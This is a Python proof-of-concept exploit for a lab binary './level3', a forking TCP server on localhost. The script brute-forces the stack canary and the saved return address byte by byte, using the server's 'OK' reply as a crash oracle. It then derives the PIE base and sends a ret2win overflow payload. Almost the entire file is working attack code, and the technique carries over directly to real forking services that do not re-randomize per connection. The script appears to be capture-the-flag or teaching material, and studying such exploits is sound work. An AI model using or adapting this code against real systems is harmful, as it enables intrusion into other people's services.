"""PIE/ASLR and Stack Canary bypass proof-of-concept exploit for ./level3.

Launches the vulnerable ./level3 forking TCP server and exploits the stack
buffer overflow in vuln() combined with the "OK\\n" survival oracle. Because
the server fork()s a child per connection without re-randomizing its address
space, every child inherits the exact same stack canary and PIE/ASLR layout,
which lets the exploit brute-force both secrets byte-by-byte across many
short-lived connections: first the runtime stack canary, then the saved return
address inside main(). From the leaked return address it computes the PIE base
alongside win() and a ret gadget using static ELF offsets, and finally sends a
stack buffer overflow payload that preserves the canary while redirecting
execution to win().
"""

import subprocess
import socket
import time

# Static offsets relative to the compiled ./level3 ELF PIE base address
OFFSET_MAIN_NEXT_COMMAND = 0x15a0  # Return address in main() immediately following the call to vuln()
OFFSET_WIN = 0x13b3                # Offset of win()
OFFSET_VULN_RET = 0x13b2           # Offset of the ret instruction in vuln() (stack-alignment gadget)
HOST = "127.0.0.1"                 # Loopback address the target server binds to
PORT = 8080                        # TCP port the target server listens on


def find_base_win_vuln(leaked_addr):
    """Compute runtime PIE base, win(), and ret-gadget addresses from a leaked return address.

    Args:
        leaked_addr (str): Hexadecimal string of the leaked return address inside main().

    Returns:
        tuple[str, str, str]: A 3-tuple of 0x-prefixed hex strings:
            - base: Calculated runtime PIE base address of the executable.
            - win: Calculated runtime address of win().
            - vuln_ret: Calculated runtime address of the ret gadget in vuln().
    """
    base = f"{int(leaked_addr,16)-OFFSET_MAIN_NEXT_COMMAND:#x}"
    win = f"{int(leaked_addr,16)-OFFSET_MAIN_NEXT_COMMAND+OFFSET_WIN:#x}"
    vuln_ret = f"{int(leaked_addr,16)-OFFSET_MAIN_NEXT_COMMAND+OFFSET_VULN_RET:#x}"
    return base, win, vuln_ret


def recv_exact(sock, n):
    """Read exactly n bytes from a socket, returning early if the peer disconnects.

    Loops on recv() until n bytes are accumulated. A crashed child (SSP abort or
    invalid return address) closes the connection without sending "OK\\n", so a
    short/empty read is what signals the caller that a guess was wrong.

    Args:
        sock (socket.socket): Connected stream socket to read from.
        n (int): Number of bytes requested.

    Returns:
        bytes: Exactly n bytes on success, or fewer if the peer closed early.
    """
    buf = b''
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:               # Peer closed the connection before n bytes arrived
            return buf
        buf += chunk
    return buf


def guess_canary(hacker_socket):
    """Brute-force the 8-byte stack canary one byte at a time via the crash oracle.

    The canary's least-significant byte is always NUL (standard SSP terminator),
    so it is assumed and only the remaining 7 bytes are searched. For each
    unknown byte, the 64-byte buffer and stack padding are filled with 72 null
    bytes up to the canary, the bytes recovered so far plus one guess byte are
    appended, and the connection is retried. A guess that yields "OK\\n" left the
    canary intact (the child survived), so it is correct; any other response is
    an SSP abort and the next value is tried.

    Args:
        hacker_socket (socket.socket): Initial connected socket to the target
            (reconnected internally after every guess).

    Returns:
        str: The recovered canary as a 0x-prefixed hex string (little-endian byte order).
    """
    bytes_to_guess_canary=7
    canary_bytes=b"\x00"            # Known NUL least-significant byte of the canary
    while bytes_to_guess_canary != 0:
        for i in range(256):        # Try all 256 values for the current unknown byte
            hacker_socket.sendall(b'\x00'*72+canary_bytes+bytes([i]))
            x=recv_exact(hacker_socket, 4)
            hacker_socket.close()
            # Reconnect: each child handles exactly one connection
            hacker_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            hacker_socket.connect((HOST,PORT))
            if x == b"OK\n":        # Child survived -> this canary byte is correct
                bytes_to_guess_canary -= 1
                canary_bytes+=bytes([i])
                break
    hacker_socket.close()
    return f"{int.from_bytes(canary_bytes, "little"):#x}"


def guess_return_address(hacker_socket, canary_bytes):
    """Brute-force the saved return address of vuln() byte-by-byte via the crash oracle.

    The already-recovered canary (plus 8 bytes of saved RBP) is kept in place so
    children keep surviving while the saved return address is searched. The low
    12 bits of that address are fixed by the ELF layout and preserved under
    ASLR, so only the 4 high bits of the low two bytes are searched (16
    candidates) before the remaining bytes are searched 256 values at a time. A
    guess that leaves a valid return target yields "OK\\n".

    Args:
        hacker_socket (socket.socket): Initial connected socket to the target
            (reconnected internally after every guess).
        canary_bytes (bytes): The recovered canary as 8 little-endian bytes.

    Returns:
        str: The recovered saved return address as a 0x-prefixed hex string (little-endian byte order).
    """
    bytes_to_guess_return=6
    return_address_bytes=b""
    low_12=OFFSET_MAIN_NEXT_COMMAND&0x0FFF   # Page offset preserved under ASLR -> low 12 bits known
    for hi_4 in range(16):          # Only the 4 bits above the known page offset are unknown
        low_2bytes = ((hi_4 << 12) | low_12).to_bytes(2,byteorder="little")
        hacker_socket.sendall(b'\x00'*72+canary_bytes+b'\x00'*8+low_2bytes)
        x=recv_exact(hacker_socket, 4)
        hacker_socket.close()
        hacker_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        hacker_socket.connect((HOST, PORT))
        if x == b"OK\n":            # Correct low two bytes of the return address found
            return_address_bytes+=low_2bytes
            break
    while bytes_to_guess_return != 0:
        for i in range(256):        # Brute-force each remaining address byte
            hacker_socket.sendall(b'\x00'*72+canary_bytes+b'\x00'*8+return_address_bytes+bytes([i]))
            x=recv_exact(hacker_socket, 4)
            hacker_socket.close()
            hacker_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            hacker_socket.connect((HOST, PORT))
            if x == b"OK\n":        # Child survived -> this address byte is correct
                bytes_to_guess_return -= 1
                return_address_bytes+=bytes([i])
                break
    hacker_socket.close()
    return f"{int.from_bytes(return_address_bytes, "little"):#x}"


def main():
    """Run ./level3, brute-force the canary and return address, then send the ret2win payload."""
    hacker_socket = None
    proc = None
    # Spawn the target server with piped standard streams
    proc = subprocess.Popen(["./level3"], stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    try:
        # Wait for the server's "listening" banner before connecting
        print(proc.stdout.readline().decode(), end="")

        # Stage 1: Recover the runtime stack canary across reconnecting children
        hacker_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        hacker_socket.connect((HOST,PORT))
        canary_address = guess_canary(hacker_socket)
        print(f"Canary: {canary_address}")

        # Stage 2: Recover the saved return address into main(), leaking the PIE base
        hacker_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        hacker_socket.connect((HOST,PORT))
        return_address = guess_return_address(hacker_socket, int(canary_address,16).to_bytes(8, byteorder="little"))
        print(f"Return address: {return_address}")

        # Resolve runtime PIE base, win(), and ret gadget addresses from the leaked code pointer
        base_addr, win_addr, vuln_ret = find_base_win_vuln(return_address)
        print(f"Base address: {base_addr}\nWin address: {win_addr}\nVuln ret address: {vuln_ret}")

        # Stage 3: Send the final overflow that redirects execution to win()
        hacker_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        hacker_socket.connect((HOST,PORT))
        canary_bytes = int(canary_address, 16).to_bytes(8, byteorder='little')
        vuln_ret_bytes = int(vuln_ret, 16).to_bytes(8, byteorder='little')
        win_addr_bytes = int(win_addr, 16).to_bytes(8, byteorder='little')
        # Layout: 72 bytes padding | canary | 8 bytes saved RBP | ret gadget (16-byte alignment) | win()
        hacker_socket.sendall(b'\x00'*72+canary_bytes+b'\x00'*8+vuln_ret_bytes+win_addr_bytes)
        # Read back the 14-byte "ASLR bypassed\n" success message written by win()
        print(recv_exact(hacker_socket, 14).decode())
    finally:
        # Clean up: stop the target server and close the socket
        proc.terminate()
        hacker_socket.close()
        try:
            proc.wait(timeout=2)
        except subprocess.TimeoutExpired:
            proc.kill()
            proc.wait()


if __name__=="__main__":
    main()